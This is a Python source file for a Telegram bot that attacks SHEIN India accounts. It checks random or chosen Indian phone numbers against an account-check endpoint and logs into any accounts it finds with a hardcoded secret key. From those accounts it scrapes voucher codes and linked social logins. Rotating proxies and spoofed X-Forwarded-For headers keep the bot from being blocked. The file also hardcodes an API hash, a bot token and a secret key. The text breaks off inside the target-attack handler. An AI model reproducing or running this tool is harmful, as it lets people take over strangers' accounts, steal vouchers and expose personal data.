import asyncio
import random
import logging
import requests
import aiohttp
import os
import json
import re
import time
from concurrent.futures import ThreadPoolExecutor
try:
    asyncio.get_event_loop()
except RuntimeError:
    asyncio.set_event_loop(asyncio.new_event_loop())

from pyrogram import Client, filters
from pyrogram.types import InlineKeyboardMarkup, InlineKeyboardButton
from pyrogram.errors import FloodWait, UserNotParticipant, ChatAdminRequired

# ================= CONFIGURATION =================
API_ID = 36457500
API_HASH = "ed41218def2cf8b2794ba91744f9687b"
BOT_TOKEN = "8567542187:AAH7FDGHyeds8DvRrk_0_tLJDtO6urWRU0M"
SECRET_KEY = "3LFcKwBTXcsMzO5LaUbNYoyMSpt7M3RP5dW9ifWffzg"
ADMIN_ID = 7473862999
BASE_URL_CREATOR = "https://shein-creator-backend-151437891745.asia-south1.run.app"
BASE_URL_UAAS = "https://api.sheinindia.in/uaas"
BASE_URL_RIL = "https://api.sheinindia.in/rilfnlwebservices/v2/rilfnl"


# FORCE JOIN CONFIG
FORCE_JOIN_CHANNELS = [
    {"username": "savanop121", "url": "https://t.me/savanop121"},
    {"username": "savangroup1", "url": "https://t.me/savangroup1"},
    {"username": "sheininfo1", "url": "https://t.me/sheininfo1"}
]

# OPTIMIZED BATCH SIZE
BATCH_SIZE = 10

# CACHE SETTINGS
JOIN_CHECK_CACHE_TIME = 300  # 5 minutes cache
USER_JOIN_CACHE = {}  # user_id -> {"timestamp": time, "joined": True/False}

# PROXY CONFIG
PROXY_FILE = "proxy.txt"
PROXY_LIST = []
PROXY_INDEX = 0
PROXY_ENABLED = False

# CREDIT FOOTER
FOOTER = "\n\n👨‍💻 **Made by:** @savanop"

logging.basicConfig(level=logging.ERROR)
logger = logging.getLogger(__name__)

# Suppress asyncio noise
logging.getLogger("asyncio").setLevel(logging.CRITICAL)

# ================= PROXY LOADER =================
def load_proxies():
    """Load proxies from proxy.txt file"""
    global PROXY_LIST, PROXY_ENABLED
    
    if not os.path.exists(PROXY_FILE):
        print(f"[⚠️] Proxy file '{PROXY_FILE}' not found. Running without proxies.")
        PROXY_ENABLED = False
        return
    
    try:
        with open(PROXY_FILE, 'r') as f:
            proxies = [line.strip() for line in f if line.strip()]
        
        # Validate proxy formats
        valid_proxies = []
        skipped_count = 0
        for proxy in proxies:
            # Check common proxy formats
            if re.match(r'^\d+\.\d+\.\d+\.\d+:\d+$', proxy):  # IP:PORT
                valid_proxies.append(f"http://{proxy}")
            elif proxy.startswith(('http://', 'https://', 'socks4://', 'socks5://')):
                valid_proxies.append(proxy)
            elif ':' in proxy and '@' in proxy:  # user:pass@ip:port
                valid_proxies.append(f"http://{proxy}")
            else:
                skipped_count += 1
        
        if skipped_count > 0:
            print(f"[ℹ️] Skipped {skipped_count} invalid lines in {PROXY_FILE} (Only IP:PORT or URL supported)")
        
        PROXY_LIST = valid_proxies
        
        if PROXY_LIST:
            print(f"[✅] Loaded {len(PROXY_LIST)} proxies from {PROXY_FILE}")
            
            # Warning for low proxy count
            if len(PROXY_LIST) < 10 and BATCH_SIZE > 10:
                print(f"[⚠️] WARNING: You have {len(PROXY_LIST)} proxies but BATCH_SIZE is {BATCH_SIZE}!")
                print(f"[⚠️] This will cause many requests from same IP and likely lead to errors/bans.")
            
            PROXY_ENABLED = True
        else:
            print(f"[⚠️] No valid proxies found in {PROXY_FILE}")
            PROXY_ENABLED = False
            
    except Exception as e:
        print(f"[❌] Error loading proxies: {e}")
        PROXY_ENABLED = False

def get_next_proxy():
    """Get next proxy with smart rotation (Random + Recycle)"""
    global PROXY_LIST
    
    if not PROXY_ENABLED or not PROXY_LIST:
        return None
    
    # Filter out failed proxies
    available_proxies = [p for p in PROXY_LIST if p not in engine.proxy_stats['failed_proxies']]
    
    # If all proxies failed, recycle them!
    if not available_proxies:
        print("[♻️] All proxies failed! Recycling proxy list...")
        engine.proxy_stats['failed_proxies'].clear()
        available_proxies = PROXY_LIST
    
    # Select RANDOM proxy to ensure distribution
    return random.choice(available_proxies)

def get_proxy_dict():
    """Get proxy dictionary for requests/aiohttp"""
    proxy_url = get_next_proxy()
    if not proxy_url:
        return None
    
    # Return proxy dict based on proxy type
    if proxy_url.startswith('socks'):
        return {
            'http': proxy_url,
            'https': proxy_url
        }
    else:
        return {
            'http': proxy_url,
            'https': proxy_url
        }

def get_aiohttp_proxy():
    """Get proxy URL for aiohttp"""
    proxy_url = get_next_proxy()
    if not proxy_url:
        return None
    
    # aiohttp handles different proxy formats
    return proxy_url

# ================= PHONE NUMBER NORMALIZER =================
def normalize_indian_phone(phone):
    """
    Normalize Indian phone numbers to 10-digit format.
    Supports:
    - 9876543210
    - +919876543210
    - 919876543210
    - 09876543210
    - 00919876543210
    """
    if not phone:
        return None
    
    # Remove all non-digit characters except '+'
    phone = str(phone).strip()
    
    # Remove spaces, hyphens, brackets
    phone = re.sub(r'[^\d+]', '', phone)
    
    # Remove leading '+' if present
    if phone.startswith('+'):
        phone = phone[1:]
    
    # Handle international codes
    if phone.startswith('91') and len(phone) > 10:
        phone = phone[2:]  # Remove 91
    
    # Handle 0 prefix
    if phone.startswith('0'):
        phone = phone[1:]
    
    # Handle double zero prefix (0091)
    if phone.startswith('0091'):
        phone = phone[4:]
    
    # Final validation - must be 10 digits and start with 6-9
    if len(phone) == 10 and phone[0] in '6789':
        return phone
    elif len(phone) > 10:
        # Take last 10 digits
        phone = phone[-10:]
        if phone[0] in '6789':
            return phone
    
    return None

# ================= ENHANCED CORE LOGIC =================
class SheinEngine:
    def __init__(self):
        self.session = requests.Session()
        self.executor = ThreadPoolExecutor(max_workers=10)
        # User-specific tracking
        self.user_scanning = {}  # user_id -> {"is_scanning": True, "total_scans": 0, "total_hits": 0}
        self.lock = asyncio.Lock()
        
        # Proxy statistics
        self.proxy_stats = {
            'total_requests': 0,
            'proxy_requests': 0,
            'failed_proxies': set(),
            'last_proxy_rotation': time.time()
        }

    def rand_ip(self):
        return f"{random.randint(49, 150)}.{random.randint(10, 255)}.{random.randint(10, 255)}.{random.randint(1, 255)}"
    
    def gen_device_id(self):
        return os.urandom(8).hex()

    def gen_phone_batch(self, count):
        """Generate multiple phone numbers at once"""
        return [f"9{random.randint(100000000, 999999999)}" for _ in range(count)]

    # Get Guest Token with proxy support
    def get_guest_token(self):
        url = f"{BASE_URL_UAAS}/jwt/token/client"
        headers = {
            "Client_type": "Android/29", "Client_version": "1.0.8", "User-Agent": "Android",
            "X-Tenant-Id": "SHEIN", "Ad_id": self.gen_device_id(), "X-Tenant": "B2C", 
            "X-Forwarded-For": self.rand_ip(), "Content-Type": "application/x-www-form-urlencoded"
        }
        
        proxies = get_proxy_dict() if PROXY_ENABLED else None
        self.proxy_stats['total_requests'] += 1
        if proxies:
            self.proxy_stats['proxy_requests'] += 1
        
        try:
            resp = self.session.post(
                url, 
                data="grantType=client_credentials&clientName=trusted_client&clientSecret=secret", 
                headers=headers, 
                timeout=10,
                proxies=proxies
            )
            if resp.status_code == 200: 
                return resp.json().get('access_token')
        except Exception as e:
            logger.error(f"Token error: {e}")
            # Mark proxy as failed if it was used
            if proxies and hasattr(e, 'proxy'):
                proxy_url = str(e.proxy)
                self.proxy_stats['failed_proxies'].add(proxy_url)
                print(f"[⚠️] Proxy failed: {proxy_url}")
        return None

    # TARGET ATTACK: SINGLE ACCOUNT CHECK with proxy support
    def check_single_target_sync(self, phone, user_id):
        """Check single target account - SYNC VERSION"""
        try:
            print(f"[🎯] User {user_id} checking target: {phone}")
            
            # Get fresh token
            tToken = self.get_guest_token()
            if not tToken: 
                return "❌ **Guest Token Failed**\nPlease try again after 30 seconds."
            
            url = f"{BASE_URL_UAAS}/accountCheck?client_type=Android%2F29&client_version=1.0.8"
            headers = {
                "Authorization": f"Bearer {tToken}", 
                "X-Tenant": "B2C", 
                "User-Agent": "Android", 
                "Content-Type": "application/x-www-form-urlencoded",
                "Ad_id": self.gen_device_id(), 
                "X-Forwarded-For": self.rand_ip()
            }
            
            proxies = get_proxy_dict() if PROXY_ENABLED else None
            self.proxy_stats['total_requests'] += 1
            if proxies:
                self.proxy_stats['proxy_requests'] += 1
            
            resp = self.session.post(url, data=f"mobileNumber={phone}", headers=headers, timeout=10, proxies=proxies)
            
            if resp.status_code == 200:
                j = resp.json()
                if j.get('success') is True and j.get('encryptedId'):
                    enc = j['encryptedId']
                    print(f"[✅] Account found for: {phone}")
                    
                    # Login to account with proxy
                    c_token = self.login(phone, enc)
                    if not c_token: 
                        return f"""
⚠️ **Account Found but Login Failed**
📱 Phone: `{phone}`
🆔 ID: `{enc[:15]}...`
🔒 Reason: 403 Forbidden or Server Error
💡 Try again after 5 minutes
"""
                    
                    # Scrape data with proxy
                    data = self.scrape(c_token, enc)
                    
                    # Format result
                    result = f"""
✅ **🎯 TARGET ACCOUNT HACKED 🎯**

📱 **Phone:** `{phone}`
🆔 **User ID:** `{enc[:15]}...`
🔗 **Social Links:** {data['socials']}

💰 **VOUCHERS FOUND:**
"""
                    if data['coupons']:
                        for idx, coupon in enumerate(data['coupons'][:15], 1):
                            expiry = coupon.get('exp', 'N/A')
                            if expiry and expiry != 'N/A':
                                expiry = expiry[:10]
                            result += f"{idx}. `{coupon['code']}` - ₹{coupon['amt']}"
                            if coupon.get('exp'):
                                result += f" (Exp: {expiry})"
                            result += "\n"
                        
                        if len(data['coupons']) > 15:
                            result += f"\n... and {len(data['coupons']) - 15} more vouchers"
                        
                        try:
                            total_value = sum(float(str(c['amt']).replace(',', '')) for c in data['coupons'] if c['amt'] and str(c['amt']).replace(',', '').replace('.', '').isdigit())
                            result += f"\n💵 **Total Value:** ₹{total_value:,.2f}"
                        except:
                            result += f"\n💵 **Total Vouchers:** {len(data['coupons'])}"
                    else:
                        result += "❌ No vouchers found in this account"
                    
                    result += f"\n\n⚡ **Hacked Successfully by SHEIN GOD MODE**{FOOTER}"
                    return result
                else:
                    return f"""
❌ **Account Not Found**
📱 Phone: `{phone}`
📊 Status: Safe / Not Registered
💡 This number is not registered on SHEIN
"""
            
            elif resp.status_code == 403:
                return f"""
🔒 **403 Forbidden**
📱 Phone: `{phone}`
🚫 Reason: IP Blocked by SHEIN
⏰ Try again after 10 minutes
"""
            
            else:
                return f"""
⚠️ **Server Error**
📱 Phone: `{phone}`
📡 Status Code: {resp.status_code}
💡 Server might be down, try later
"""
                
        except Exception as e:
            logger.error(f"Target check error for {user_id}: {e}")
            # Mark proxy as failed if it was used
            if hasattr(e, 'proxy'):
                proxy_url = str(e.proxy)
                self.proxy_stats['failed_proxies'].add(proxy_url)
                print(f"[⚠️] Proxy failed: {proxy_url}")
            
            return f"""
❌ **Error Checking Account**
📱 Phone: `{phone}`
⚠️ Error: {str(e)[:100]}
💡 Please try again
"""

    # 1000x SCAN: MASS BATCH CHECK with proxy support
    async def mass_scan_batch(self, session: aiohttp.ClientSession, guest_token, user_id):
        """Mass scan 1000 numbers at once"""
        # Generate all 1000 numbers at once
        all_numbers = self.gen_phone_batch(BATCH_SIZE)
        print(f"\n[🚀] User {user_id}: Generated {BATCH_SIZE} numbers for mass scan")
        
        url = f"{BASE_URL_UAAS}/accountCheck?client_type=Android%2F29&client_version=1.0.8"
        hits = []
        
        async def check_number(phone):
            try:
                headers = {
                    "Authorization": f"Bearer {guest_token}",
                    "X-Tenant": "B2C",
                    "User-Agent": "Android",
                    "Content-Type": "application/x-www-form-urlencoded",
                    "Accept": "application/json",
                    "X-Forwarded-For": self.rand_ip(),
                    "Ad_id": self.gen_device_id()
                }
                
                # Log request
                print(f"[⤴️] Checking: {phone}")
                
                # Get proxy for this request
                proxy_url = get_aiohttp_proxy() if PROXY_ENABLED else None
                
                async with session.post(
                    url, 
                    data=f"mobileNumber={phone}", 
                    headers=headers, 
                    timeout=10, 
                    ssl=False,
                    proxy=proxy_url
                ) as resp:
                    # Log Status Code (User Request)
                    print(f"[🔄] {phone} -> Status: {resp.status}")
                    
                    if resp.status == 200:
                        txt = await resp.text()
                        try:
                            j = json.loads(txt)
                            if j.get('success') is True and j.get('encryptedId'):
                                return (phone, j.get('encryptedId'))
                        except:
                            pass
            except Exception as e:
                # Detailed Error Logging
                err_msg = str(e)
                proxy_info = f" | Proxy: {proxy_url}" if proxy_url else ""
                
                if "502" in err_msg or "Bad Gateway" in err_msg:
                    print(f"[⚠️] 502 Bad Gateway {proxy_info}")
                elif "ServerDisconnectedError" in err_msg:
                    print(f"[⚠️] Server Disconnected {proxy_info}")
                elif "ClientConnectorError" in err_msg:
                    print(f"[❌] Connection Failed {proxy_info}")
                elif "ClientProxyConnectionError" in err_msg:
                    print(f"[❌] Proxy Connection Error {proxy_info}")
                elif "gaierror" in err_msg or "Name or service not known" in err_msg:
                    print(f"[❌] DNS/Network Error {proxy_info}")
                else: 
                    print(f"[⚠️] Error checking {phone}: {err_msg} {proxy_info}")
                    
                # Mark failed proxy
                if proxies and proxy_url:
                     engine.proxy_stats['failed_proxies'].add(proxy_url)
                pass
            return None
        
        # Launch all requests in parallel
        print(f"[⚡] User {user_id}: Launching {len(all_numbers)} parallel requests...")
        tasks = [check_number(phone) for phone in all_numbers]
        results = await asyncio.gather(*tasks, return_exceptions=True)
        
        # Collect hits
        for result in results:
            if result and isinstance(result, tuple):
                hits.append(result)
        
        print(f"[✅] User {user_id}: Batch complete! Hits: {len(hits)}/{len(all_numbers)}")
        return all_numbers, hits

    def crack_scan_hit(self, phone, enc_id):
        """Crack found hit - get vouchers"""
        c_token = self.login(phone, enc_id)
        if not c_token: 
            return None
        return self.scrape(c_token, enc_id)

    def login(self, phone, enc_id):
        """Login to account with proxy"""
        url = f"{BASE_URL_CREATOR}/api/v1/auth/generate-token"
        headers = {
            "User-Agent": "Mozilla/5.0 (Linux; Android 14) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
            "Content-Type": "application/json",
            "X-Forwarded-For": self.rand_ip()
        }
        payload = {
            "client_type": "Android/29", 
            "phone_number": phone, 
            "secret_key": SECRET_KEY, 
            "user_id": enc_id, 
            "user_name": "CrackedUser", 
            "gender": "FEMALE", 
            "client_version": "1.0.8"
        }
        
        proxies = get_proxy_dict() if PROXY_ENABLED else None
        self.proxy_stats['total_requests'] += 1
        if proxies:
            self.proxy_stats['proxy_requests'] += 1
        
        try:
            resp = self.session.post(url, json=payload, headers=headers, timeout=20, proxies=proxies)
            if resp.status_code in [200, 201]: 
                return resp.json().get('access_token')
        except Exception as e:
            logger.error(f"Login error for {phone}: {e}")
            if proxies and hasattr(e, 'proxy'):
                proxy_url = str(e.proxy)
                self.proxy_stats['failed_proxies'].add(proxy_url)
        return None

    def scrape(self, token, enc_id):
        """Scrape account data with proxy"""
        results = {"socials": "❌ Not Linked", "coupons": []}
        auth_headers = {
            "Authorization": f"Bearer {token}", 
            "X-Forwarded-For": self.rand_ip(), 
            "X-Tenant": "B2C",
            "Client_type": "Android/29", 
            "Client_version": "1.0.8",
            "User-Agent": "Mozilla/5.0 (Linux; Android 14) AppleWebKit/537.36"
        }
        
        proxies = get_proxy_dict() if PROXY_ENABLED else None
        self.proxy_stats['total_requests'] += 1
        if proxies:
            self.proxy_stats['proxy_requests'] += 1
        
        # Main Coupons
        try:
            r = self.session.get(f"{BASE_URL_RIL}/users/{enc_id}/couponbonanza?fields=FULL", 
                                headers=auth_headers, timeout=10, proxies=proxies)
            if r.status_code == 200:
                for c in r.json().get('coupons', []):
                    results["coupons"].append({
                        'code': c.get('code'), 
                        'amt': c.get('value'), 
                        'exp': c.get('expiry_date')
                    })
        except Exception as e:
            print(f"Coupon error: {e}")
            pass
        
        # Creator Coupons
        try:
            r = self.session.get(f"{BASE_URL_CREATOR}/api/v1/user", 
                                headers=auth_headers, timeout=10, proxies=proxies)
            if r.ok:
                j = r.json()
                v = j.get('user_data', {}).get('vouchers', [])
                vd = j.get('user_data', {}).get('voucher_data')
                if vd: 
                    v.append(vd)
                for i in v:
                    results["coupons"].append({
                        'code': i.get('voucher_code'), 
                        'amt': i.get('voucher_amount'), 
                        'exp': i.get('expiry_date')
                    })
        except Exception as e:
            print(f"Creator coupon error: {e}")
            pass
        
        # Instagram
        try:
            r = self.session.get(f"{BASE_URL_RIL}/users/current", 
                                headers=auth_headers, timeout=5, proxies=proxies)
            if r.ok:
                d = r.json()
                if d.get('socialLoginList'): 
                    results["socials"] = f"✅ {d['socialLoginList']}"
        except Exception as e:
            print(f"Social check error: {e}")
            pass
        
        return results

    # User-specific stats management
    def init_user_stats(self, user_id):
        """Initialize stats for a user"""
        if user_id not in self.user_scanning:
            self.user_scanning[user_id] = {
                "is_scanning": False,
                "total_scans": 0,
                "total_hits": 0,
                "batch_count": 0
            }
    
    def get_user_stats(self, user_id):
        """Get stats for a user"""
        self.init_user_stats(user_id)
        return self.user_scanning[user_id]
    
    def update_user_stats(self, user_id, scans=0, hits=0):
        """Update user stats"""
        self.init_user_stats(user_id)
        if scans:
            self.user_scanning[user_id]["total_scans"] += scans
        if hits:
            self.user_scanning[user_id]["total_hits"] += hits
    
    def set_user_scanning(self, user_id, scanning):
        """Set scanning status for user"""
        self.init_user_stats(user_id)
        self.user_scanning[user_id]["is_scanning"] = scanning
    
    def increment_batch_count(self, user_id):
        """Increment batch count for user"""
        self.init_user_stats(user_id)
        self.user_scanning[user_id]["batch_count"] += 1
    
    def get_proxy_stats(self):
        """Get proxy usage statistics"""
        return self.proxy_stats

# ================= PYROGRAM BOT =================
# Load proxies before creating engine
load_proxies()

app = Client("shein_cracker_bot", api_id=API_ID, api_hash=API_HASH, bot_token=BOT_TOKEN)
engine = SheinEngine()

# User states storage
user_states = {}  # user_id -> "waiting_for_phone"
PENDING_REQUESTS = set() # Store (user_id, channel_username) tuples

@app.on_chat_join_request()
async def join_req_handler(client, message):
    """Auto-detect join requests"""
    try:
        user = message.from_user
        chat = message.chat
        if user and chat:
            key = (user.id, chat.username)
            PENDING_REQUESTS.add(key)
    except:
        pass

# ================= ENHANCED CHANNEL CHECK SYSTEM =================
async def check_joined_with_cache(client, user_id, force_check=False):
    """
    Check if user has joined all required channels with caching.
    Returns: (all_joined, not_joined_channels, joined_channels)
    """
    current_time = time.time()
    
    # Check cache first (unless forced)
    if not force_check and user_id in USER_JOIN_CACHE:
        cache_data = USER_JOIN_CACHE[user_id]
        if current_time - cache_data["timestamp"] < JOIN_CHECK_CACHE_TIME:
            return cache_data["all_joined"], cache_data["not_joined"], cache_data["joined"]
    
    not_joined = []
    joined = []
    
    for ch in FORCE_JOIN_CHANNELS:
        ch_username = ch["username"]
        try:
            member = await client.get_chat_member(ch_username, user_id)
            
            # If confirmed member, REMOVE them from pending requests (cleanup)
            if member.status in ["member", "administrator", "creator", "restricted"]:
                PENDING_REQUESTS.discard((user_id, ch_username))
                joined.append(ch)
                continue
                
            # If not member, check if they sent a pending request
            if member.status in ["left", "kicked", "banned"]:
                if (user_id, ch_username) in PENDING_REQUESTS:
                    joined.append(ch) # Treat as joined
                    continue
                not_joined.append(ch)
        except UserNotParticipant:
            if (user_id, ch_username) in PENDING_REQUESTS:
                joined.append(ch) # Treat as joined
                continue
            not_joined.append(ch)
        except ChatAdminRequired:
             # If bot can't check, assume joined to not block
            joined.append(ch)
        except Exception as e:
            not_joined.append(ch)
    
    all_joined = len(not_joined) == 0
    
    # Update cache
    USER_JOIN_CACHE[user_id] = {
        "timestamp": current_time,
        "all_joined": all_joined,
        "not_joined": not_joined,
        "joined": joined,
        "cached_until": current_time + JOIN_CHECK_CACHE_TIME
    }
    
    return all_joined, not_joined, joined

def clear_user_cache(user_id):
    """Clear cache for a specific user"""
    if user_id in USER_JOIN_CACHE:
        del USER_JOIN_CACHE[user_id]

def join_keyboard(not_joined_channels, joined_channels=None):
    """Create keyboard with join buttons for missing channels only"""
    kb = []
    
    # Show only channels user hasn't joined
    for ch in not_joined_channels:
        kb.append([InlineKeyboardButton(f"🔔 Join {ch['username']}", url=ch['url'])])
    
    # Show already joined channels info if any
    if joined_channels:
        kb.append([InlineKeyboardButton(f"✅ {len(joined_channels)}/{len(FORCE_JOIN_CHANNELS)} Joined", callback_data="dummy")])
    
    kb.append([InlineKeyboardButton("✅ VERIFY JOINED", callback_data="verify_join")])
    return InlineKeyboardMarkup(kb)

def main_kb():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🎯 TARGET ATTACK", callback_data="target"), 
         InlineKeyboardButton("⚡ 1000x MASS SCAN", callback_data="mass_scan")],
        [InlineKeyboardButton("📊 MY STATS", callback_data="stats"),
         InlineKeyboardButton("🛑 STOP MY SCAN", callback_data="stop")],
        [InlineKeyboardButton("🔧 PROXY INFO", callback_data="proxy_info")]
    ])

def scan_stop_kb():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🛑 STOP SCANNING", callback_data="stop")]
    ])

async def require_join_check(client, user_id, chat_id, message_id=None, callback_query=None):
    """
    Middleware to check if user is ADMIN and has joined channels.
    """
    # 1. ADMIN CHECK (Priority)
    if user_id != ADMIN_ID:
        access_denied_text = f"""
🛑 **ACCESS DENIED** 🛑

⚠️ **This bot is PRIVATE.**
Only the Admin (ID: `{ADMIN_ID}`) can use this bot.

🆔 Your ID: `{user_id}`
"""
        if callback_query:
            await callback_query.answer("⛔ Admin Only!", show_alert=True)
            await callback_query.message.edit_text(access_denied_text)
        else:
            await client.send_message(chat_id, access_denied_text)
        return False

    all_joined, not_joined, joined = await check_joined_with_cache(client, user_id)
    
    if not all_joined:
        # Clear cache to force fresh check next time
        clear_user_cache(user_id)
        
        # Create message text
        if joined:
            message_text = f"""
⚠️ **ACCESS DENIED** ⚠️

✅ **Already Joined:** {len(joined)}/{len(FORCE_JOIN_CHANNELS)} channels
❌ **Missing:** {len(not_joined)} channels

You must join ALL channels to use this bot.
If you just joined, click VERIFY below.
"""
        else:
            message_text = f"""
⚠️ **ACCESS DENIED** ⚠️

You must join ALL our channels to use SHEIN GOD MODE:

1️⃣ @savanop121
2️⃣ @savangroup1  
3️⃣ @sheininfo1

Join all channels and click VERIFY.
"""
        
        if callback_query:
            try:
                await callback_query.answer("❌ Join all channels first!", show_alert=True)
            except:
                pass
            
            try:
                await callback_query.message.edit_text(
                    message_text,
                    reply_markup=join_keyboard(not_joined, joined)
                )
            except:
                pass
        elif message_id:
            try:
                await client.edit_message_text(
                    chat_id=chat_id,
                    message_id=message_id,
                    text=message_text,
                    reply_markup=join_keyboard(not_joined, joined)
                )
            except:
                await client.send_message(
                    chat_id=chat_id,
                    text=message_text,
                    reply_markup=join_keyboard(not_joined, joined)
                )
        else:
            await client.send_message(
                chat_id=chat_id,
                text=message_text,
                reply_markup=join_keyboard(not_joined, joined)
            )
        
        return False
    
    return True

# ================= BOT HANDLERS =================

@app.on_message(filters.command("start"))
async def start(client, message):
    user_id = message.from_user.id
    
    # Always clear cache on start to get fresh status
    clear_user_cache(user_id)
    
    # Check join status
    all_joined, not_joined, joined = await check_joined_with_cache(client, user_id, force_check=True)
    
    if not all_joined:
        if joined:
            status_text = f"✅ Joined: {len(joined)}/{len(FORCE_JOIN_CHANNELS)} | ❌ Missing: {len(not_joined)}"
        else:
            status_text = "❌ Not joined any channel"
        
        await message.reply_text(
            f"🔐 **SHEIN GOD MODE - ACCESS REQUIRED**\n\n"
            f"{status_text}\n\n"
            f"**Required Channels:**\n"
            f"• @savanop121\n"
            f"• @savangroup1\n"
            f"• @sheininfo1\n\n"
            f"Join ALL channels and click VERIFY:",
            reply_markup=join_keyboard(not_joined, joined)
        )
        return
    
    user_stats = engine.get_user_stats(user_id)
    
    welcome_text = f"""
💎 **SHEIN TITANIUM v10 (GOD MODE)** 💎

👤 **Welcome:** {message.from_user.first_name}
✅ **Status:** Verified Member
🌐 **Proxy Mode:** {'✅ ACTIVE' if PROXY_ENABLED else '❌ DISABLED'}

🔥 **FEATURES:**
• 🎯 **Target Attack:** Hack specific account
• ⚡ **1000x Mass Scan:** Find random accounts  
• 🔓 **Auto-Crack:** Extract all vouchers
• 🛡️ **Stealth Mode:** Anti-ban protection with proxies
• 👥 **Multi-User:** Unlimited users support

📊 **YOUR STATS:**
• Total Scanned: `{user_stats['total_scans']:,}`
• Total Hits: `{user_stats['total_hits']:,}`

Choose an option below:{FOOTER}
"""
    
    await message.reply_text(welcome_text, reply_markup=main_kb())

@app.on_callback_query(filters.regex("proxy_info"))
async def proxy_info(client, callback):
    """Show proxy information and stats"""
    user_id = callback.from_user.id
    
    # Check join status
    if not await require_join_check(client, user_id, callback.message.chat.id,
                                  callback_query=callback):
        return
    
    proxy_stats = engine.get_proxy_stats()
    
    if not PROXY_ENABLED:
        info_text = """
🔧 **PROXY SYSTEM STATUS**

❌ **PROXIES DISABLED**
No proxy.txt file found or no valid proxies loaded.

📁 **Required:** Create `proxy.txt` file with proxies
📝 **Format:** One proxy per line

✅ **Supported Formats:**
1. IP:PORT
   Example: `123.45.67.89:8080`
   
2. http://IP:PORT
   Example: `http://123.45.67.89:8080`
   
3. socks5://IP:PORT
   Example: `socks5://123.45.67.89:1080`
   
4. user:pass@IP:PORT
   Example: `user123:pass456@123.45.67.89:8080`

⚠️ **Without proxies, you may get IP banned faster!**
"""
    else:
        active_proxies = len(PROXY_LIST)
        failed_proxies = len(proxy_stats['failed_proxies'])
        working_proxies = active_proxies - failed_proxies
        proxy_usage = (proxy_stats['proxy_requests'] / proxy_stats['total_requests'] * 100) if proxy_stats['total_requests'] > 0 else 0
        
        info_text = f"""
🔧 **PROXY SYSTEM STATUS**

✅ **PROXY MODE:** ACTIVE
📊 **Statistics:**
• Total Proxies: `{active_proxies}`
• Working Proxies: `{working_proxies}`
• Failed Proxies: `{failed_proxies}`
• Total Requests: `{proxy_stats['total_requests']:,}`
• Proxy Requests: `{proxy_stats['proxy_requests']:,}`
• Proxy Usage: `{proxy_usage:.1f}%`

⚡ **Current Proxy Rotation:**
• Round-robin rotation
• Auto-rotation per request
• Failed proxies are skipped

🔒 **Security Benefits:**
• Prevents IP blocking
• Distributes requests
• Increases success rate
• Hides your real IP

📁 **Loaded from:** `{PROXY_FILE}`
"""
    
    await callback.message.edit_text(
        info_text,
        reply_markup=InlineKeyboardMarkup([
            [InlineKeyboardButton("🔄 RELOAD PROXIES", callback_data="reload_proxies"),
             InlineKeyboardButton("📊 YOUR STATS", callback_data="stats")],
            [InlineKeyboardButton("🏠 MAIN MENU", callback_data="back_to_main")]
        ])
    )

@app.on_callback_query(filters.regex("reload_proxies"))
async def reload_proxies_cb(client, callback):
    """Reload proxies from file"""
    user_id = callback.from_user.id
    
    # Check join status
    if not await require_join_check(client, user_id, callback.message.chat.id,
                                  callback_query=callback):
        return
    
    await callback.answer("🔄 Reloading proxies...", show_alert=False)
    
    # Reload proxies
    load_proxies()
    
    if PROXY_ENABLED:
        await callback.message.edit_text(
            f"✅ **Proxies Reloaded Successfully!**\n\n"
            f"📊 **Status:**\n"
            f"• Total Proxies: `{len(PROXY_LIST)}`\n"
            f"• Proxy Mode: ✅ ACTIVE\n"
            f"• Rotation: Round-robin\n\n"
            f"🔧 All requests will now use the new proxy list.",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("🔧 PROXY INFO", callback_data="proxy_info"),
                 InlineKeyboardButton("🏠 MAIN MENU", callback_data="back_to_main")]
            ])
        )
    else:
        await callback.message.edit_text(
            f"❌ **Proxy Reload Failed!**\n\n"
            f"Could not load valid proxies from `{PROXY_FILE}`\n\n"
            f"⚠️ **Troubleshooting:**\n"
            f"1. Check if `{PROXY_FILE}` exists\n"
            f"2. Verify proxy format\n"
            f"3. Ensure one proxy per line\n"
            f"4. Check file permissions",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("🔧 PROXY INFO", callback_data="proxy_info"),
                 InlineKeyboardButton("🏠 MAIN MENU", callback_data="back_to_main")]
            ])
        )

@app.on_callback_query(filters.regex("verify_join"))
async def verify_cb(client, callback):
    user_id = callback.from_user.id
    
    # Clear cache and force fresh check
    clear_user_cache(user_id)
    
    all_joined, not_joined, joined = await check_joined_with_cache(client, user_id, force_check=True)
    
    if not all_joined:
        if joined:
            status_msg = f"❌ Still missing {len(not_joined)} channels!"
        else:
            status_msg = "❌ Not joined any channel!"
        
        try:
            await callback.answer(status_msg, show_alert=True)
        except:
            pass
        
        await callback.message.edit_text(
            f"🔐 **VERIFICATION FAILED**\n\n"
            f"✅ **Joined:** {len(joined)}/{len(FORCE_JOIN_CHANNELS)}\n"
            f"❌ **Missing:** {len(not_joined)}\n\n"
            f"Join all channels and try again:",
            reply_markup=join_keyboard(not_joined, joined)
        )
    else:
        try:
            await callback.answer("✅ Verification Successful!", show_alert=False)
        except:
            pass
        
        user_stats = engine.get_user_stats(user_id)
        
        await callback.message.edit_text(
            f"💎 **SHEIN TITANIUM v10 (GOD MODE)**\n\n"
            f"👤 **Welcome:** {callback.from_user.first_name}\n"
            f"✅ **Status:** Verified Member\n"
            f"🌐 **Proxy Mode:** {'✅ ACTIVE' if PROXY_ENABLED else '❌ DISABLED'}\n\n"
            f"📊 **Your Stats:**\n"
            f"• Scanned: `{user_stats['total_scans']:,}`\n"
            f"• Hits: `{user_stats['total_hits']:,}`\n\n"
            f"Choose an option:",
            reply_markup=main_kb()
        )

@app.on_callback_query(filters.regex("target"))
async def cb_target(client, callback):
    user_id = callback.from_user.id
    
    # Check join status
    if not await require_join_check(client, user_id, callback.message.chat.id, 
                                  callback_query=callback):
        return
    
    # Set state
    user_states[user_id] = "waiting_for_phone"
    
    await callback.message.edit_text(
        f"🎯 **TARGET ATTACK MODE**\n\n"
        f"🌐 **Proxy Status:** {'✅ ACTIVE' if PROXY_ENABLED else '❌ DISABLED'}\n\n"
        f"Send me the Indian phone number you want to hack:\n\n"
        f"✅ **ACCEPTED FORMATS:**\n"
        f"• 9876543210\n"
        f"• +919876543210\n"
